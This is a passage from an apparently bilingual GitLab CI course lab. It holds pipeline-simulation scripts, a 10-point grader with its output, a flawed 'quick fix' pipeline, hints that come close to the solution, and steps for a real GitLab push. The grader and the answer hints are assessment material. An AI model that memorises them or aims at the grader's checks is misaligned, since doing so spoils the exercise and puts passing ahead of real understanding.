        return { ...kq, coJunit: Boolean(kq.goi &amp;&amp; fs.existsSync(path.join(kq.goi, 'bao-cao/junit.xml'))) };
      });
    }
    return xong;
  } finally {
    fs.rmSync(goc, { recursive: true, force: true });
  }
}</code></pre>
<p>The two "look at today" programs, <code>01-hien-trang.mjs</code> and <code>02-hai-may.mjs</code>:</p>
<pre><code class="language-javascript">// Timing and gates of a CI file. Usage: node 01-hien-trang.mjs &lt;ci-file&gt;...
import path from 'node:path';
import { DONG_DAU, SU_KIEN, doc, docYaml, pipeline, lich } from './gitlab-gia.mjs';

const phut = docYaml(new URL('./phut.json', import.meta.url));
console.log(DONG_DAU);
console.log('thời lượng từng job lấy từ phut.json: SỐ GIẢ ĐỊNH, không đo');
for (const tep of process.argv.slice(2)) {
  const c = doc(path.resolve(tep));
  const jobs = pipeline(c, SU_KIEN['push main'][0]);
  const gio = [1, 2, Infinity].map((cho) =&gt; lich(c, jobs, phut, { cho }).tong);
  console.log(&#96;&#92;n== &#36;{path.basename(tep)}&#96;);
  console.log(&#96;push main: &#36;{gio[0]} phút (1 chỗ) | &#36;{gio[1]} phút (2 chỗ) | &#36;{gio[2]} phút (đủ chỗ)&#96;);
  for (const t of ['lint', 'test', 'tich-hop', 'smoke']) {
    const chay = lich(c, jobs, phut, { hong: [t] }).daChay.has('deploy-staging');
    console.log(&#96;  &#36;{&#96;&#36;{t} đỏ&#96;.padEnd(12)} -&gt; deploy-staging &#36;{chay ? 'VẪN CHẠY' : 'bị chặn'}&#96;);
  }
}</code></pre>
<pre><code class="language-javascript">// The handover smoke job on TWO runners. Commands REALLY run; cache = one folder per runner.
// Usage: node 02-hai-may.mjs &lt;labflow-folder&gt;
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { doc, cacBan } from './gitlab-gia.mjs';
import { chayBan } from './chay-job.mjs';

const labflow = process.argv[2] ?? '../labflow';
const c = doc(path.resolve('ban-giao.gitlab-ci.yml'));
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
const may = (ten) =&gt; path.join(goc, ten);
const chay = (ten, runner, hong) =&gt; chayBan(cacBan(ten, c.jobs[ten])[0], { labflow, goc, hong, kho: may(runner) });
const dong = (r) =&gt; r.ra.split('&#92;n').filter((d) =&gt; /^(&#92;d{3} |SMOKE)|No such file/.test(d))
  .map((d) =&gt; &#96;    &#36;{d.replace(/^bash: line &#92;d+: /, '')}&#96;).join('&#92;n');
const inRa = (tieuDe, r) =&gt; console.log(&#96;&#36;{tieuDe}&#92;n  smoke: mã thoát &#36;{r.ma}&#92;n&#36;{dong(r)}&#96;);
try {
  console.log('MÔ PHỎNG hai runner (cache của mỗi runner là một thư mục); lệnh trong job chạy thật bằng bash');
  chay('build', 'runner-A');
  inRa('1) mã tốt: build trên A, smoke cũng trên A', chay('smoke', 'runner-A'));
  inRa('2) mã tốt: smoke rơi sang runner B chưa có cache', chay('smoke', 'runner-B'));
  chay('build', 'runner-B');                         // B holds yesterday's build
  chay('build', 'runner-A', 'route');                // today the code is broken, built on A
  inRa('3) mã HỎNG, build trên A, smoke rơi sang B còn cache cũ', chay('smoke', 'runner-B', 'route'));
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>The grader <code>cham.mjs</code> is in the Rubric section. From inside <code>b76</code> run:</p>
<pre><code class="language-bash">node 01-hien-trang.mjs ban-giao.gitlab-ci.yml
node 02-hai-may.mjs ../labflow
cp ban-giao.gitlab-ci.yml ban-cua-toi.gitlab-ci.yml
node cham.mjs ban-cua-toi.gitlab-ci.yml ../labflow</code></pre>
<div class="callout warn"><p><strong>Port 20441.</strong> The <code>smoke</code> job runs with <code>PORT=20441</code> on <code>127.0.0.1</code>. If another program listens there, stop it first, otherwise <code>smoke</code> questions the wrong app.</p></div>

<h3>See it 1: where the time goes</h3>
<p>Run on the authoring machine (macOS arm64, Node 26.8.1). The minutes are <em>assumptions</em> fed into the simulation, not measurements. The programs print in Vietnamese: "chỗ" = slot, "đủ chỗ" = enough slots, "đỏ" = red, "bị chặn" = blocked, "VẪN CHẠY" = still runs:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
thời lượng từng job lấy từ phut.json: SỐ GIẢ ĐỊNH, không đo

== ban-giao.gitlab-ci.yml
push main: 26 phút (1 chỗ) | 18 phút (2 chỗ) | 13 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging bị chặn
  test đỏ      -&gt; deploy-staging bị chặn
  tich-hop đỏ  -&gt; deploy-staging bị chặn
  smoke đỏ     -&gt; deploy-staging bị chặn</div>
<p>A slot is one job that can run at a time. Three things to read:</p>
<ul>
<li>Even with enough slots it takes 13 minutes, because each stage waits for the slowest job of the previous one.</li>
<li>With a single slot it grows to 26 minutes. <code>needs</code> does not create machines.</li>
<li>All four red checks block the deploy. This file is <strong>slow but correctly ordered</strong>. Do not lose that while speeding it up.</li>
</ul>

<h3>See it 2: one smoke command, three results</h3>
<p>The handover file passes <code>dist/</code> (the build output) from <code>build</code> to <code>smoke</code> through the <em>cache</em>. By default, without a <em>distributed cache</em> (a cache store shared between runners, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">lesson 7.2</a>), a cache lives on each runner (the machine taking jobs). With a distributed cache it can still miss or be stale, so <code>dist/</code> must still travel as an artifact. The program fakes two runners with two folders; bash really runs the job commands. "mã thoát" = exit code, "mã HỎNG" = broken code:</p>
<div class="out">MÔ PHỎNG hai runner (cache của mỗi runner là một thư mục); lệnh trong job chạy thật bằng bash
1) mã tốt: build trên A, smoke cũng trên A
  smoke: mã thoát 0
    200 /health
    200 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE OK
2) mã tốt: smoke rơi sang runner B chưa có cache
  smoke: mã thoát 127
    bash: dist/ci/smoke.sh: No such file or directory
3) mã HỎNG, build trên A, smoke rơi sang B còn cache cũ
  smoke: mã thoát 0
    200 /health
    200 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE OK</div>
<p>Case 2 is your mentor's "a retry fixes it": the job turns green when it lands on the right machine. Case 3 is far worse. The code has lost the <code>/api/phong</code> route, yet <code>smoke</code> prints <code>200</code> and passes, because it checked the <strong>old build</strong> still sitting in the locker.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Cache · a locker for speed</span><span class="lz-v">By default, without a distributed cache, each runner has its own. Shared or not, it may be empty or stale. Only for things you can download again, such as <code>.npm/</code>.</span></div><div class="lz-layer"><span class="lz-k">Artifact · a crate shipped through GitLab</span><span class="lz-v">Travels from this pipeline to the later job. For <code>dist/</code> and reports.</span></div></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "a retry is green, the runner must be flaky".</strong> A failure that comes and goes usually means the job relies on something nobody guarantees: the cache, files left on the machine, a lucky order. Retrying hides the symptom. Avoid it by asking "if this machine were completely empty, would the job still be right?". It is the same lesson as cuongthai.com on 18/08/2026: a green build does not mean what you built actually runs, so check the very thing you will ship.</p></div>

<h3>Rubric: the 10-point grader</h3>
<table><thead><tr><th>#</th><th>Criterion (1 point each)</th><th>How the grader checks</th></tr></thead><tbody>
<tr><td>1</td><td>Shared template</td><td>Reads the YAML</td></tr>
<tr><td>2</td><td>Push to <code>main</code> within 9 minutes</td><td>Simulation with <code>phut.json</code></td></tr>
<tr><td>3</td><td>A red check means no deploy</td><td>Simulation, each job turned red in turn</td></tr>
<tr><td>4</td><td>Correct <code>parallel</code> and <code>matrix</code></td><td><strong>Real run</strong>, counting how often each test file runs; deliberate syntax errors</td></tr>
<tr><td>5</td><td>Cache and artifacts in their roles</td><td>Reads YAML + <strong>real run</strong> with an empty cache</td></tr>
<tr><td>6</td><td>Database service</td><td>Reads YAML (no PostgreSQL is run)</td></tr>
<tr><td>7</td><td>Variables right and sealed</td><td>Simulated delivery + <strong>real run</strong> of the deploy job</td></tr>
<tr><td>8</td><td>Right events</td><td>Simulation of four events</td></tr>
<tr><td>9</td><td>Timeout, interrupt, retry, queueing</td><td>Reads the YAML</td></tr>
<tr><td>10</td><td>Tells the truth and keeps the report</td><td><strong>Real run</strong> with broken code</td></tr>
</tbody></table>
<p>Save as <code>b76/cham.mjs</code>:</p>
<pre><code class="language-javascript">// Lab 7 grader — out of 10. Usage: node cham.mjs &lt;ci-file&gt; &lt;labflow-folder&gt;
// Simulates pipelines + REALLY runs the job commands. NOT real GitLab.
import path from 'node:path';
import os from 'node:os';
import fs from 'node:fs';
import { DONG_DAU, SU_KIEN, doc, docYaml, pipeline, lich, bienCua } from './gitlab-gia.mjs';
import { chayPipeline, chayBan } from './chay-job.mjs';

const [tep = 'ban-giao.gitlab-ci.yml', labflow = '../labflow'] = process.argv.slice(2);
const khoBien = docYaml(new URL('./kho-bien.yml', import.meta.url));
const phut = docYaml(new URL('./phut.json', import.meta.url));
const c = doc(path.resolve(tep));
const j = c.jobs;
const thieu = Object.keys(phut).filter((t) =&gt; !j[t]);
if (thieu.length) throw new Error(&#96;thiếu job: &#36;{thieu.join(', ')} (giữ đúng tên sáu job)&#96;);

const main = pipeline(c, SU_KIEN['push main'][0]) ?? {};
const KIEM = ['lint', 'test', 'tich-hop', 'smoke'];
const tieuChi = [];
const them = (ten, loi) =&gt; tieuChi.push({ ten, loi: [...new Set(loi)] });
const lenh = (job) =&gt; [...(job.before_script ?? []), ...job.script];

// real runs, one pass per kind of breakage
const luot = Object.fromEntries([undefined, 'logic', 'route', 'cu-phap-src', 'cu-phap-test']
  .map((h) =&gt; [h ?? 'tot', chayPipeline(c, { labflow, khoBien, hong: h })]));
const doJob = (l, ten) =&gt; (luot[l][ten] ?? []).some((k) =&gt; typeof k.ma === 'number' &amp;&amp; k.ma !== 0);
const xanh = (l, ten) =&gt; (luot[l][ten] ?? []).length &gt; 0 &amp;&amp; luot[l][ten].every((k) =&gt; k.ma === 0);

// 1. shared template
them('mẫu dùng chung: include có ghim, job Node extends', [
  ...(c.includes.length ? [] : ['chưa include tệp mẫu nào']),
  ...c.includes.filter((i) =&gt; !i.local &amp;&amp; !(i.project &amp;&amp; i.ref &amp;&amp; !['main', 'master'].includes(i.ref)))
    .map(() =&gt; 'include từ ngoài mà không ghim ref'),
  ...['lint', 'test', 'build'].filter((t) =&gt; !j[t].chaMe.length).map((t) =&gt; &#96;&#36;{t} chưa dùng extends&#96;),
]);
// 2. time
const { tong } = lich(c, main, phut);
them('push main xong trong 9 phút (số giả định)', tong &lt;= 9 ? [] : [&#96;đang là &#36;{tong} phút&#96;]);
// 3. fast without dropping a gate
them('một phép kiểm đỏ thì deploy-staging không chạy', [
  ...(main['deploy-staging'] ? [] : ['push main không có deploy-staging']),
  ...KIEM.filter((t) =&gt; !main[t]).map((t) =&gt; &#96;push main thiếu &#36;{t}&#96;),
  ...KIEM.filter((t) =&gt; main[t] &amp;&amp; lich(c, main, phut, { hong: [t] }).daChay.has('deploy-staging'))
    .map((t) =&gt; &#96;&#36;{t} đỏ mà deploy vẫn chạy&#96;),
]);
// 4. parallel and matrix
{
  const loi = [];
  const vet = (luot.tot.test ?? []).flatMap((k) =&gt; k.vet);
  if (!(j.test.parallel &gt;= 2)) loi.push('test chưa chia parallel');
  for (const t of ['dat-phong.test.mjs', 'phong.test.mjs']) {
    const lan = vet.filter((x) =&gt; x === t).length;
    if (lan !== 1) loi.push(&#96;&#36;{t} được chạy &#36;{lan} lần (phải đúng 1)&#96;);
  }
  if (!j.lint.parallel?.matrix) loi.push('lint chưa dùng parallel:matrix');
  if (!doJob('cu-phap-src', 'lint')) loi.push('src sai cú pháp mà lint không đỏ');
  if (!doJob('cu-phap-test', 'lint')) loi.push('test sai cú pháp mà lint không đỏ');
  them('chia việc: mỗi tệp test một lần, lint phủ src và test', loi);
}
// 5. cache and artifacts
{
  const loi = [];
  for (const [ten, job] of Object.entries(j)) {
    const k = job.cache;
    if (!k || (Array.isArray(k) &amp;&amp; !k.length)) continue;
    if (job.services || !job.chaMe.length &amp;&amp; !lenh(job).some((l) =&gt; l.includes('npm'))) loi.push(&#96;&#36;{ten} kéo cache mà không dùng&#96;);
    if (!k.key?.files?.includes('package-lock.json')) loi.push(&#96;&#36;{ten}: khoá cache không theo package-lock.json&#96;);
    if (k.paths.some((p) =&gt; p !== '.npm/')) loi.push(&#96;&#36;{ten}: cache chứa &#36;{k.paths.filter((p) =&gt; p !== '.npm/')}&#96;);
  }
  const a = j.build.artifacts;
  if (!a?.paths?.some((p) =&gt; p.startsWith('dist'))) loi.push('build chưa giao dist/ bằng artifacts');
  if (a &amp;&amp; !a.expire_in) loi.push('artifact của build chưa có expire_in');
  if (!xanh('tot', 'smoke')) loi.push('chạy thật: xoá cache thì smoke không xanh');
  them('xoá cache vẫn đúng: .npm là cache, dist là artifact', loi);
}
// 6. service
{
  const job = j['tich-hop'];
  const loi = [];
  const sv = (job.services ?? []).map((s) =&gt; (typeof s === 'string' ? { name: s } : s));
  if (!sv.some((s) =&gt; /^postgres:(?!latest)&#92;d/.test(s.name))) loi.push('service postgres chưa ghim phiên bản');
  if (!/:(?!latest)&#92;d/.test(job.image ?? '')) loi.push('image của job chưa ghim');
  const may = job.variables.DATABASE_URL?.match(/@([^:/]+)/)?.[1];
  if (!sv.some((s) =&gt; (s.alias ?? s.name.split(':')[0]) === may)) loi.push('DATABASE_URL không trỏ tên service');
  if (lenh(job).some((l) =&gt; /^&#92;s*sleep&#92;s+&#92;d/.test(l))) loi.push('chờ CSDL bằng sleep');
  if (!lenh(job).some((l) =&gt; /cho-db|pg_isready/.test(l))) loi.push('không chờ CSDL sẵn sàng');
  them('tich-hop: service ghim bản, chờ có điều kiện', loi);
}
// 7. variables
{
  const loi = [];
  const job = j['deploy-staging'];
  const biMat = khoBien.bien[0].value;
  if (Object.values(j).some((x) =&gt; Object.entries(x.variables).some(
    ([k, v]) =&gt; /TOKEN|PASSWORD|SECRET/.test(k) &amp;&amp; !String(v).startsWith('$')))) loi.push('bí mật viết thẳng trong YAML');
  const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
  try {
    const u = { id: 'd', ten: 'deploy-staging', job: { ...job, cache: null, artifacts: null }, env: {} };
    const co = chayBan(u, { labflow, goc, bien: bienCua(job, SU_KIEN['push main'][0], khoBien) });
    const khong = chayBan(u, { labflow, goc, bien: job.variables });
    if (!bienCua(job, SU_KIEN['push main'][0], khoBien).API_TOKEN?.includes(biMat)) loi.push('trên main, deploy không nhận API_TOKEN của staging');
    if (co.ma !== 0) loi.push(&#96;có token mà deploy đỏ (mã &#36;{co.ma})&#96;);
    const kin = [biMat, job.variables.API_TOKEN].filter(Boolean);
    if (kin.flatMap((x) =&gt; [x, Buffer.from(x).toString('base64')]).some((x) =&gt; co.ra.includes(x))) loi.push('log deploy in ra token');
    if (/&#92;$&#92;{#API_TOKEN&#92;}|token dai &#92;d/.test(&#96;&#36;{lenh(job)} &#36;{co.ra}&#96;)) loi.push('log deploy in độ dài token');
    if (khong.ma === 0) loi.push('thiếu token mà deploy vẫn xanh');
  } finally {
    fs.rmSync(goc, { recursive: true, force: true });
  }
  them('biến: đúng environment, thiếu thì đỏ, không in ra', loi);
}
// 8. events
{
  const loi = [];
  for (const [suKien, ds] of Object.entries(SU_KIEN)) {
    const co = ds.map((b) =&gt; pipeline(c, b)).filter(Boolean);
    if (co.length !== 1) loi.push(&#96;&#36;{suKien}: &#36;{co.length} pipeline&#96;);
    if (suKien !== 'push main' &amp;&amp; co.some((p) =&gt; p['deploy-staging'])) loi.push(&#96;deploy lọt vào: &#36;{suKien}&#96;);
    if (co.some((p) =&gt; KIEM.some((t) =&gt; !p[t]))) loi.push(&#96;&#36;{suKien}: thiếu phép kiểm&#96;);
  }
  them('một hành động một pipeline, deploy chỉ khi push main', loi);
}
// 9. interrupt, timeout, retry, queueing
{
  const loi = [];
  for (const [ten, job] of Object.entries(j)) {
    const deploy = ten === 'deploy-staging';
    if (!job.timeout) loi.push(&#96;&#36;{ten} chưa có timeout&#96;);
    if (job.interruptible !== !deploy) loi.push(&#96;&#36;{ten}: interruptible phải là &#36;{!deploy}&#96;);
    const r = job.retry;
    const muBuong = typeof r === 'number' ? r &gt; 0 : r &amp;&amp; (!r.when || [r.when].flat().some((w) =&gt; /script_failure|always/.test(w)));
    if (muBuong) loi.push(&#96;&#36;{ten}: retry chạy lại cả lỗi script&#96;);
    if (deploy &amp;&amp; (typeof r === 'number' ? r : r?.max)) loi.push('deploy không được tự chạy lại');
  }
  if (!j['deploy-staging'].resource_group) loi.push('deploy-staging chưa có resource_group');
  them('timeout, interruptible, retry, resource_group', loi);
}
// 10. tells the truth
{
  const loi = [];
  if (!xanh('tot', 'test') || !xanh('tot', 'smoke')) loi.push('mã tốt mà test hoặc smoke không xanh');
  if (!doJob('logic', 'test')) loi.push('logic sai mà test không đỏ');
  if (!doJob('route', 'smoke')) loi.push('thiếu route mà smoke không đỏ');
  if (!j.test.artifacts?.reports?.junit) loi.push('chưa khai báo cáo junit');
  else if (!(luot.logic.test ?? []).some((k) =&gt; k.ma !== 0 &amp;&amp; k.coJunit)) loi.push('mảnh đỏ không để lại junit.xml');
  them('chạy thật: hỏng thì đỏ, và báo cáo test còn lại', loi);
}

console.log(DONG_DAU);
console.log(&#96;tệp: &#36;{path.basename(tep)}&#96;);
tieuChi.forEach((t, i) =&gt; {
  console.log(&#96;&#36;{t.loi.length ? 'HỎNG' : 'ĐẠT '}  &#36;{i + 1}. &#36;{t.ten}&#96;);
  for (const l of t.loi.slice(0, 3)) console.log(&#96;        - &#36;{l}&#96;);
  if (t.loi.length &gt; 3) console.log(&#96;        - … và &#36;{t.loi.length - 3} lỗi nữa&#96;);
});
console.log(&#96;Tổng: &#36;{tieuChi.filter((t) =&gt; !t.loi.length).length}/10&#96;);</code></pre>
<p>Grading the handover file ("HỎNG" = failed, "ĐẠT" = passed, "Tổng" = total):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: ban-giao.gitlab-ci.yml
HỎNG  1. mẫu dùng chung: include có ghim, job Node extends
        - chưa include tệp mẫu nào
        - lint chưa dùng extends
        - test chưa dùng extends
        - … và 1 lỗi nữa
HỎNG  2. push main xong trong 9 phút (số giả định)
        - đang là 13 phút
ĐẠT   3. một phép kiểm đỏ thì deploy-staging không chạy
HỎNG  4. chia việc: mỗi tệp test một lần, lint phủ src và test
        - dat-phong.test.mjs được chạy 2 lần (phải đúng 1)
        - phong.test.mjs được chạy 2 lần (phải đúng 1)
        - lint chưa dùng parallel:matrix
        - … và 1 lỗi nữa
HỎNG  5. xoá cache vẫn đúng: .npm là cache, dist là artifact
        - lint: khoá cache không theo package-lock.json
        - lint: cache chứa dist/
        - test: khoá cache không theo package-lock.json
        - … và 14 lỗi nữa
HỎNG  6. tich-hop: service ghim bản, chờ có điều kiện
        - service postgres chưa ghim phiên bản
        - image của job chưa ghim
        - chờ CSDL bằng sleep
        - … và 1 lỗi nữa
HỎNG  7. biến: đúng environment, thiếu thì đỏ, không in ra
        - bí mật viết thẳng trong YAML
        - trên main, deploy không nhận API_TOKEN của staging
        - log deploy in ra token
        - … và 1 lỗi nữa
HỎNG  8. một hành động một pipeline, deploy chỉ khi push main
        - deploy lọt vào: push feat/a, chưa có MR
        - deploy lọt vào: push feat/a, đang có MR
        - deploy lọt vào: lịch đêm trên main
HỎNG  9. timeout, interruptible, retry, resource_group
        - lint chưa có timeout
        - lint: interruptible phải là true
        - lint: retry chạy lại cả lỗi script
        - … và 17 lỗi nữa
HỎNG  10. chạy thật: hỏng thì đỏ, và báo cáo test còn lại
        - mã tốt mà test hoặc smoke không xanh
        - chưa khai báo cáo junit
Tổng: 1/10</div>

<h3>The "quick fix" trap: fastest, yet 2/10</h3>
<p>Someone was told to "make it fast". They added <code>needs</code> aggressively, sharded the tests, pinned PostgreSQL and removed the token from the YAML. Because <code>tich-hop</code> "often fails", they added <code>allow_failure: true</code>. To "check the token arrives", they print its length. This is the file <code>sua-voi.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu, deploy]

default:
  image: node:22
  tags: [jgc-lab]
  retry: 2
  interruptible: true
  timeout: 10 minutes
  cache:
    key: $CI_COMMIT_REF_SLUG
    paths: [.npm/, dist/]

.node: &amp;node
  before_script:
    - npm ci --cache .npm --prefer-offline

lint:
  &lt;&lt;: *node
  stage: kiem
  script:
    - node --check src/server.mjs

test:
  &lt;&lt;: *node
  stage: kiem
  parallel: 2
  script:
    - node --test --test-shard="$CI_NODE_INDEX/$CI_NODE_TOTAL"

tich-hop:
  stage: kiem
  allow_failure: true
  image: postgres:17-alpine
  services:
    - name: postgres:17-alpine
      alias: db
  variables:
    POSTGRES_DB: labflow_test
    POSTGRES_USER: labflow
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  script:
    - ./ci/cho-db.sh 30
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

build:
  &lt;&lt;: *node
  stage: build
  needs: []
  script:
    - mkdir -p dist/ci
    - cp -r src package.json dist/
    - cp ci/smoke.sh dist/ci/

smoke:
  stage: thu
  needs: [build]
  script:
    - bash dist/ci/smoke.sh

deploy-staging:
  stage: deploy
  needs: [smoke]
  environment: staging
  script:
    - echo "deploy staging $CI_COMMIT_SHORT_SHA"
    - echo "token dai &#36;{#API_TOKEN} ky tu"</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: sua-voi.gitlab-ci.yml
HỎNG  1. mẫu dùng chung: include có ghim, job Node extends
        - chưa include tệp mẫu nào
        - lint chưa dùng extends
        - test chưa dùng extends
        - … và 1 lỗi nữa
ĐẠT   2. push main xong trong 9 phút (số giả định)
HỎNG  3. một phép kiểm đỏ thì deploy-staging không chạy
        - lint đỏ mà deploy vẫn chạy
        - test đỏ mà deploy vẫn chạy
        - tich-hop đỏ mà deploy vẫn chạy
HỎNG  4. chia việc: mỗi tệp test một lần, lint phủ src và test
        - lint chưa dùng parallel:matrix
        - test sai cú pháp mà lint không đỏ
HỎNG  5. xoá cache vẫn đúng: .npm là cache, dist là artifact
        - lint: khoá cache không theo package-lock.json
        - lint: cache chứa dist/
        - test: khoá cache không theo package-lock.json
        - … và 14 lỗi nữa
ĐẠT   6. tich-hop: service ghim bản, chờ có điều kiện
HỎNG  7. biến: đúng environment, thiếu thì đỏ, không in ra
        - log deploy in độ dài token
        - thiếu token mà deploy vẫn xanh
HỎNG  8. một hành động một pipeline, deploy chỉ khi push main
        - deploy lọt vào: push feat/a, chưa có MR
        - deploy lọt vào: push feat/a, đang có MR
        - deploy lọt vào: lịch đêm trên main
HỎNG  9. timeout, interruptible, retry, resource_group
        - lint chưa có timeout
        - lint: retry chạy lại cả lỗi script
        - test chưa có timeout
        - … và 12 lỗi nữa
HỎNG  10. chạy thật: hỏng thì đỏ, và báo cáo test còn lại
        - mã tốt mà test hoặc smoke không xanh
        - chưa khai báo cáo junit
Tổng: 2/10</div>
<p><strong>Why is printing the length a mistake too?</strong> The length is also information about the secret: it narrows guessing and hints at the kind of token. To check that the variable reaches the job, use <code>: "$&#123;API_TOKEN:?API_TOKEN is missing&#125;"</code>: an empty variable turns the job red with that message, a set one prints nothing, <em>provided <code>set -x</code> is off</em> (with it on, bash prints this line too, value included).</p>
<p>Three files side by side with <code>01-hien-trang.mjs</code> (the third is the solution; reading the numbers is fine):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
thời lượng từng job lấy từ phut.json: SỐ GIẢ ĐỊNH, không đo

== ban-giao.gitlab-ci.yml
push main: 26 phút (1 chỗ) | 18 phút (2 chỗ) | 13 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging bị chặn
  test đỏ      -&gt; deploy-staging bị chặn
  tich-hop đỏ  -&gt; deploy-staging bị chặn
  smoke đỏ     -&gt; deploy-staging bị chặn

== sua-voi.gitlab-ci.yml
push main: 20 phút (1 chỗ) | 12 phút (2 chỗ) | 7 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging VẪN CHẠY
  test đỏ      -&gt; deploy-staging VẪN CHẠY
  tich-hop đỏ  -&gt; deploy-staging VẪN CHẠY
  smoke đỏ     -&gt; deploy-staging bị chặn

== loi-giai.gitlab-ci.yml
push main: 20 phút (1 chỗ) | 11 phút (2 chỗ) | 8 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging bị chặn
  test đỏ      -&gt; deploy-staging bị chặn
  tich-hop đỏ  -&gt; deploy-staging bị chặn
  smoke đỏ     -&gt; deploy-staging bị chặn</div>
<ul>
<li>The quick fix is the fastest at 7 minutes. It is fast because <code>deploy-staging</code> now waits only for <code>smoke</code>. With <code>lint</code>, <code>test</code> or <code>tich-hop</code> red, that build still reaches staging.</li>
<li><code>needs: [smoke]</code> does not "inherit" earlier stages. A job with <code>needs</code> only looks at the arrows pointing into it.</li>
<li>The short form <code>retry: 2</code> also reruns when your test is genuinely wrong.</li>
<li>Time is one criterion out of ten. The other nine ask whether the pipeline can be trusted.</li>
</ul>

<h3>Three levels of hints: read one at a time</h3>
<p><strong>Level 1 — direction.</strong> Fix correctness first (cache/artifacts, variables, events), speed second. Before writing <code>needs</code>, draw it on paper: which job really needs the <em>files</em> of which, and which needs the <em>green result</em> of which.</p>
<p><strong>Level 2 — where to look.</strong></p>
<ul>
<li>1: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>. A hidden job (name starting with a dot) in a template file, <code>include: local</code>.</li>
<li>2, 3, 4: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>. <code>--test-shard</code> with <code>CI_NODE_INDEX</code> and <code>CI_NODE_TOTAL</code>; a matrix sets a variable you name.</li>
<li>5, 10: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">lesson 7.2</a>. <code>cache:key:files</code>, <code>policy</code>, <code>artifacts:reports:junit</code>.</li>
<li>7: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>. The line <code>: "$&#123;NAME:?message&#125;"</code> stops the script when the variable is empty.</li>
<li>6, 8, 9: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">lesson 7.5</a> and <code>workflow:rules</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">lesson 6.4</a>.</li>
</ul>
<p><strong>Level 3 — nearly the answer.</strong></p>
<table><thead><tr><th>Job</th><th>needs</th><th>Notes</th></tr></thead><tbody>
<tr><td><code>lint</code>, <code>test</code>, <code>tich-hop</code></td><td>none (first stage)</td><td>matrix · <code>parallel: 2</code> · service</td></tr>
<tr><td><code>build</code></td><td><code>lint</code></td><td>cache <code>pull-push</code>, hands over <code>dist/</code></td></tr>
<tr><td><code>smoke</code></td><td><code>build</code></td><td>receives <code>dist/</code>, needs no cache</td></tr>
<tr><td><code>deploy-staging</code></td><td><code>test</code>, <code>tich-hop</code>, <code>smoke</code></td><td><code>environment</code>, <code>resource_group</code>, <code>retry: 0</code></td></tr>
</tbody></table>
<div class="callout warn"><p><strong>Do not put <code>timeout</code> in <code>default</code>.</strong> According to the GitLab documentation (read 09/12/2026), <code>timeout</code> under <code>default</code> was only added in GitLab 19.6 and sits behind a feature flag (an administrator switch) that is off. Written on each job, or in a template the job <code>extends</code>, it does not depend on that flag. The grader ignores a <code>timeout</code> in <code>default</code> too.</p></div>

<h3>Push it to your real GitLab</h3>
<p>Do this once your version scores 10/10 locally. You need a runner tagged <code>jgc-lab</code> with the <code>docker</code> executor (lesson 0.1; the shell executor does not support <code>services</code>), and the two files <code>ci/cho-db.sh</code> and <code>ci/tich-hop.sql</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">lesson 7.5</a> already in the repository.</p>
<p><strong>Step A — the variable.</strong> Settings → CI/CD → Variables → Add variable: key <code>API_TOKEN</code>, fake value <code>gia-tri-gia-staging-0001</code>, Protected on, Masked, environment scope <code>staging</code>.</p>
<p><strong>Step B — a test branch.</strong> From <code>jgc-lab/labflow</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run inside jgc-lab/labflow; use a test branch, NEVER push straight to main
set -euo pipefail
git switch -c lab-7
cp ../b76/ban-cua-toi.gitlab-ci.yml .gitlab-ci.yml
mkdir -p ci
cp ../b76/ci/mau-node.yml ci/
cp ../b76/phong.test.mjs test/
test -x ci/cho-db.sh      # the two files from lesson 7.5 must already exist
test -f ci/tich-hop.sql
git add .gitlab-ci.yml ci test/phong.test.mjs package-lock.json
git commit -m "ci: pipeline lab 7"
git push -u origin lab-7</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab or GitLab Runner and does not use Docker) — on your machine you should see:</strong> one pipeline for branch <code>lab-7</code> with two <code>lint</code> copies, <code>test 1/2</code> and <code>test 2/2</code>, <code>tich-hop</code>, <code>build</code>, <code>smoke</code>, and no <code>deploy-staging</code>; the Tests tab shows results; the <code>tich-hop</code> log has the line saying the database is ready. <strong>Done when:</strong> every job is green. If a job is pending, check runner tags; if jobs run one by one, check the runner's <code>concurrent</code> (lesson 7.1).</p></div>
<p><strong>Step C — merge request, then merge.</strong> Open a merge request into <code>main</code>, push one more commit, merge. In the pipeline graph choose to group by <em>Job dependencies</em>.</p>
